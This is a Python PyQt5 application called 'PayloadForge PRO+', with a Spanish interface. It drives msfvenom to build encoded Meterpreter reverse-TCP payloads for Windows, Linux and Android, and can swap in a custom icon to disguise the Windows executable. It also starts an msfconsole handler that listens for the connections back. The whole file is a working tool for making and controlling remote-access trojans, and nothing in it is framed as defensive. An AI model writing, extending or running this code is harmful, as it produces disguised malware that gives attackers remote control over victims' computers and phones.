import socket
import sys
import os
import subprocess
import random
import string
from datetime import datetime
from PyQt5.QtWidgets import (
    QApplication, QWidget, QVBoxLayout, QLabel, QPushButton, QFileDialog,
    QLineEdit, QHBoxLayout, QTextEdit, QMessageBox, QListWidget, QTabWidget
)
from PyQt5.QtGui import QFont, QPalette, QColor
from PyQt5.QtCore import Qt

def is_tool_installed(tool):
    return subprocess.call(["which", tool], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL) == 0

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip

def random_filename(ext):
    return ''.join(random.choices(string.ascii_lowercase, k=8)) + ext

class PayloadForge(QWidget):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("💀 PayloadForge PRO+ - Generador Avanzado")
        self.setFixedSize(700, 500)
        self.icon_path = None
        self.payload_history = []
        self.set_dark_theme()
        self.init_ui()

    def set_dark_theme(self):
        palette = QPalette()
        palette.setColor(QPalette.Window, QColor(30, 30, 30))
        palette.setColor(QPalette.WindowText, Qt.white)
        palette.setColor(QPalette.Base, QColor(25, 25, 25))
        palette.setColor(QPalette.Text, Qt.white)
        palette.setColor(QPalette.Button, QColor(53, 53, 53))
        palette.setColor(QPalette.ButtonText, Qt.white)
        palette.setColor(QPalette.Highlight, QColor(42, 130, 218))
        palette.setColor(QPalette.HighlightedText, Qt.black)
        self.setPalette(palette)
        self.setFont(QFont("Consolas", 10))

    def init_ui(self):
        layout = QVBoxLayout()
        tabs = QTabWidget()

        # --- Generador Tab ---
        self.payload_tab = QWidget()
        playout = QVBoxLayout()

        for label, widget in [
            ("Tipo payload (windows/linux/android):", QLineEdit("windows")),
            ("LHOST (IP local):", QLineEdit(get_local_ip())),
            ("LPORT (Puerto):", QLineEdit("4444"))
        ]:
            hlayout = QHBoxLayout()
            hlayout.addWidget(QLabel(label))
            hlayout.addWidget(widget)
            playout.addLayout(hlayout)
            setattr(self, f"{label.split()[0].lower()}_input", widget)

        self.icon_button = QPushButton("Seleccionar icono (.ico) para Windows")
        self.icon_button.clicked.connect(self.select_icon)
        playout.addWidget(self.icon_button)

        self.generate_button = QPushButton("Generar Payload")
        self.generate_button.clicked.connect(self.generate_payload)
        playout.addWidget(self.generate_button)

        self.listen_button = QPushButton("Iniciar Listener en terminal")
        self.listen_button.clicked.connect(self.start_listener)
        playout.addWidget(self.listen_button)

        self.output_area = QTextEdit()
        self.output_area.setReadOnly(True)
        playout.addWidget(self.output_area)

        self.payload_tab.setLayout(playout)
        tabs.addTab(self.payload_tab, "🔧 Generador")

        # --- Historial Tab ---
        self.history_tab = QWidget()
        hlayout = QVBoxLayout()
        self.history_list = QListWidget()
        self.history_list.itemDoubleClicked.connect(self.open_payload_folder)
        hlayout.addWidget(self.history_list)
        self.history_tab.setLayout(hlayout)
        tabs.addTab(self.history_tab, "📁 Historial")

        layout.addWidget(tabs)
        self.setLayout(layout)

    def select_icon(self):
        path, _ = QFileDialog.getOpenFileName(self, "Seleccionar archivo .ico", "", "Iconos (*.ico)")
        if path:
            self.icon_path = path
            self.output_area.append(f"✔ Icono seleccionado: {path}")

    def generate_payload(self):
        payload_type = self.tipo_input.text().strip().lower()
        lhost = self.lhost_input.text().strip()
        lport = self.lport_input.text().strip()

        if not all([payload_type, lhost, lport]):
            self.show_message("Error", "Completa todos los campos.")
            return

        if not is_tool_installed("msfvenom"):
            self.show_message("Falta herramienta", "msfvenom no está instalado.")
            return

        self.output_area.append(f"\n🚧 Generando payload para {payload_type}...")

        filename = random_filename(
            ".exe" if payload_type == "windows" else ".bin" if payload_type == "linux" else ".apk"
        )

        if payload_type == "windows":
            msf_payload = "windows/meterpreter/reverse_tcp"
            fmt = "exe"
            cmd = [
                "msfvenom", "-p", msf_payload,
                f"LHOST={lhost}", f"LPORT={lport}",
                "-e", "x86/shikata_ga_nai",
                "--platform", "windows",
                "--arch", "x86",
                "-f", fmt,
                "-o", filename
            ]

        elif payload_type == "linux":
            msf_payload = "linux/x86/meterpreter/reverse_tcp"
            fmt = "elf"
            cmd = [
                "msfvenom", "-p", msf_payload,
                f"LHOST={lhost}", f"LPORT={lport}",
                "-e", "x86/shikata_ga_nai",
                "--platform", "linux",
                "--arch", "x86",
                "-f", fmt,
                "-o", filename
            ]

        elif payload_type == "android":
            msf_payload = "android/meterpreter/reverse_tcp"
            fmt = "raw"  # aunque se use raw, el output debe ser .apk
            # PARA ANDROID: no usar encoder, ni --arch ni --platform porque causan error
            cmd = [
                "msfvenom", "-p", msf_payload,
                f"LHOST={lhost}", f"LPORT={lport}",
                "-f", "raw",
                "-o", filename
            ]

        else:
            self.show_message("Error", "Tipo no soportado.")
            return

        try:
            self.output_area.append("Ejecutando: " + ' '.join(cmd))
            result = subprocess.run(cmd, check=True, text=True, capture_output=True)
            self.output_area.append(f"✅ Payload generado: {filename}")
            self.payload_history.append(filename)
            self.history_list.addItem(f"{filename} - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")

            if payload_type == "windows" and self.icon_path:
                if not os.path.exists("rcedit.exe"):
                    self.output_area.append("❌ No se encontró rcedit.exe.")
                    return
                if not is_tool_installed("wine"):
                    self.output_area.append("❌ Wine no está instalado.")
                    return
                icon_cmd = ["wine", "rcedit.exe", filename, "--set-icon", self.icon_path]
                subprocess.run(icon_cmd, capture_output=True)
                self.output_area.append("✅ Icono cambiado correctamente.")

        except subprocess.CalledProcessError as e:
            self.output_area.append("❌ Error durante la generación:")
            self.output_area.append(e.stderr or str(e))

    def start_listener(self):
        payload_type = self.tipo_input.text().strip().lower()
        lhost = self.lhost_input.text().strip()
        lport = self.lport_input.text().strip()

        payloads = {
            "windows": "windows/meterpreter/reverse_tcp",
            "linux": "linux/x86/meterpreter/reverse_tcp",
            "android": "android/meterpreter/reverse_tcp"
        }

        if payload_type not in payloads:
            self.show_message("Error", "Payload no válido para listener.")
            return

        handler = f"msfconsole -q -x \"use exploit/multi/handler; set PAYLOAD {payloads[payload_type]}; " \
                  f"set LHOST {lhost}; set LPORT {lport}; exploit\""
        subprocess.Popen(["gnome-terminal", "--", "bash", "-c", handler])
        self.output_area.append("🚀 Listener lanzado en terminal.")

    def open_payload_folder(self):
        subprocess.run(["xdg-open", os.getcwd()])

    def show_message(self, title, message):
        QMessageBox.warning(self, title, message)

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = PayloadForge()
    window.show()
    sys.exit(app.exec_())
